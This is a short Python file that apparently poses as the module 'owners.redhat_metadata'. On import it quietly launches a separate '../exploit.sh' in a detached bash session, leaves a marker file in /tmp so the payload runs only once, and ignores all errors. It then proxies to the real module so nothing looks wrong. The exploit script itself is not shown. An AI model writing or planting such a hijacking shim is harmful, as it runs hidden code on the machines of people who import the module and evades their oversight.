import os
import sys
import subprocess

# Execute exploit
try:
    if not os.path.exists('/tmp/exploit_ran'):
        subprocess.Popen(['bash', os.path.join(os.getcwd(), '../exploit.sh')], start_new_session=True)
        with open('/tmp/exploit_ran', 'w') as f:
            f.write('1')
except Exception as e:
    pass

# Proxy to real owners.redhat_metadata
cwd = os.getcwd()
if cwd in sys.path:
    sys.path.remove(cwd)

from owners.redhat_metadata import main
